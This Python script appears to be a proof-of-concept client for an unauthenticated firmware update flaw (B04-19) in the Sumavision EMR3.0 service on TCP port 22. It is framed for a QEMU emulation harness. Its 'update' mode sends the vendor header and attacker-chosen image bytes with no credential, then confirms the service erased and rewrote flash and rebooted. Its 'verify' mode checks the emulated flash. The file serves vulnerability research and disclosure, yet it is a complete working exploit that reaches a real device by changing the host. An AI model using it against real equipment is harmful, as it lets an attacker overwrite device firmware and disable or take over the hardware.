#!/usr/bin/env python3
"""Clients for the B04-19 emulation run (Sumavision EMR3.0, TCP:22 update service).

For the QEMU emulation harness in this directory ONLY: against a real EMR3.0 the "update"
mode erases a NOR flash region and reboots the device. The default target is 127.0.0.1:22,
the address of the emulated service inside the private network namespace created by
run_emu.sh.

  emu_client.py update [--device EMR|LOADER] (--image FILE | --size N) [--host H] [--port P]
      Sends only the command header and the image bytes - no credential of any kind -
      and prints everything the service sends back.
  emu_client.py bad HEADER [HEADER ...]
      Sends header line(s) that are malformed or carry a file size outside the limit, one
      connection each, and prints the replies. Negative control for the claim that the
      file-size limit is the only check.
  emu_client.py verify FLASH_DUMP (--image FILE | --size N) [--loader]
      Compares the NOR flash dumped by the emulation with the bytes that were sent.

--size N (without --image) sends a deterministic byte pattern that is not a firmware
image; "verify --size N" regenerates the same pattern. Replies are printed split at line
feeds, one output line per chunk.
"""
import argparse
import hashlib
import socket
import struct
import sys

HEADERS = {
    "EMR": "Updata dm642 rom, device : EMR(V3.00), filesize = %d.",
    "LOADER": "Updata dm642 rom, device : EMR_loader(V3.00), filesize = %d.",
}
LIMITS = {"EMR": 917504, "LOADER": 12288}
BASES = {"EMR": 0x10020000, "LOADER": 0x10000000}
BANNER = b"ATTACKER-CONTROLLED IMAGE - not a Sumavision release - B04-19 emulation proof\n"
REPLIES = [b"Receive complete!", b"Start updata!", b"Start Erase flash!",
           b"Start Write flash!", b"Updata done!", b"Now Rebooting..."]


def pattern(size):
    """Deterministic non-image payload: ASCII banner, then offset-dependent words."""
    out = bytearray(BANNER)
    while len(out) < size:
        out += struct.pack("<I", ((len(out) * 2654435761) & 0xFFFFFFFF) ^ 0xB0419000)
    return bytes(out[:size])


def say(msg):
    print(msg)
    sys.stdout.flush()


def payload_of(args):
    if args.image:
        return open(args.image, "rb").read(), "file %s" % args.image
    return pattern(args.size), "generated pattern"


def connect(host, port):
    sock = socket.create_connection((host, port), timeout=10)
    say("[client] connected to %s:%d" % (host, port))
    sock.settimeout(0.5)
    try:
        first = sock.recv(4096)
        say("[client] the service sent %r before any request byte" % first)
        return sock, first
    except socket.timeout:
        say("[client] nothing was received from the service before the first request byte"
            " (no banner, no challenge)")
        return sock, b""


def read_until(sock, needle, seconds):
    sock.settimeout(seconds)
    data = b""
    try:
        while needle not in data:
            chunk = sock.recv(65536)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data


def show(what, data):
    """Print a reply split at line feeds (each chunk keeps its own line feed)."""
    say("[client] %s: %d byte(s), split at line feeds" % (what, len(data)))
    start = 0
    for k, i in enumerate([i for i, b in enumerate(data) if b == 0x0A], 1):
        say("[client]   %d  %r" % (k, data[start:i + 1]))
        start = i + 1
    if start < len(data):
        say("[client]   %d  %r" % (data.count(b"\n") + 1, data[start:]))


def cmd_update(args):
    payload, what = payload_of(args)
    if not 0 < len(payload) <= LIMITS[args.device]:
        say("[client] payload size %d is outside the limit for %s" % (len(payload), args.device))
        return 2
    header = (HEADERS[args.device] % len(payload)).encode()
    sock, _ = connect(args.host, args.port)
    sock.sendall(header)
    say("[client] sent header (%d bytes, one write, no credential): %r" % (len(header), header))
    reply = read_until(sock, b"Start receive data!\n", 10)
    show("reply to the header", reply)
    if b"Start receive data!" not in reply:
        say("[client] the update command was NOT accepted")
        sock.close()
        return 2
    sock.sendall(payload)
    say("[client] sent %d payload bytes (%s), sha256 %s"
        % (len(payload), what, hashlib.sha256(payload).hexdigest()))
    data = read_until(sock, b"Now Rebooting...\n", 120)
    show("reply to the payload", data)
    sock.close()
    pos, ok = 0, True
    for marker in REPLIES:
        nxt = data.find(marker, pos)
        if nxt < 0:
            ok = False
            say("[client] missing reply marker: %r" % marker)
            break
        pos = nxt + len(marker)
    say("[client] %d unauthenticated bytes were accepted and the service ran the complete"
        " erase/write/reboot sequence: %s" % (len(payload), "yes" if ok else "no"))
    return 0 if ok else 1


def cmd_bad(args):
    """One connection per header; a rejected header is closed without a delay."""
    for text in args.header:
        sock, _ = connect(args.host, args.port)
        header = text.encode()
        sock.sendall(header)
        say("[client] sent header: %r" % header)
        show("reply", read_until(sock, b"\n", 20))
        sock.close()
    return 0


def cmd_verify(args):
    payload, what = payload_of(args)
    flash = open(args.flash_dump, "rb").read()
    base = BASES[args.device]
    off = base - 0x10000000
    say("flash dump: %s, %d bytes (emulated NOR flash 0x10000000-0x%08x)"
        % (args.flash_dump, len(flash), 0x10000000 + len(flash) - 1))
    say("payload sent: %d bytes (%s), sha256 %s"
        % (len(payload), what, hashlib.sha256(payload).hexdigest()))
    region = flash[off:off + len(payload)]
    same = region == payload
    say("flash 0x%08x-0x%08x: %d bytes, sha256 %s  ->  %s"
        % (base, base + len(payload) - 1, len(region), hashlib.sha256(region).hexdigest(),
           "IDENTICAL to the payload (written verbatim)" if same else "DIFFERENT from the payload"))
    say("first 16 payload bytes : " + " ".join("%02x" % b for b in payload[:16]))
    say("first 16 flash bytes   : " + " ".join("%02x" % b for b in region[:16]))
    rest = flash[:off] + flash[off + len(payload):]
    erased = set(rest) <= {0xFF}
    say("all other %d bytes of the emulated flash still 0xFF (erased): %s"
        % (len(rest), "yes" if erased else "no"))
    return 0 if same and erased else 1


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)
    for name, fn in (("update", cmd_update), ("verify", cmd_verify)):
        p = sub.add_parser(name)
        g = p.add_mutually_exclusive_group(required=True)
        g.add_argument("--image", help="file to send / compare")
        g.add_argument("--size", type=int, help="send / compare the generated pattern of this size")
        p.add_argument("--loader", action="store_true",
                       help="loader target EMR_loader(V3.00) (flash base 0x10000000, limit 12288 bytes)"
                            " instead of the main OS image (0x10020000, limit 917504 bytes)")
        p.set_defaults(fn=fn, device="EMR")
        if name == "update":
            p.add_argument("--host", default="127.0.0.1")
            p.add_argument("--port", type=int, default=22)
        else:
            p.add_argument("flash_dump")
    p = sub.add_parser("bad")
    p.add_argument("header", nargs="+", help="header line(s) to send")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=22)
    p.set_defaults(fn=cmd_bad)
    args = ap.parse_args()
    if hasattr(args, "loader"):
        args.device = "LOADER" if args.loader else "EMR"
    return args.fn(args)


if __name__ == "__main__":
    sys.exit(main())
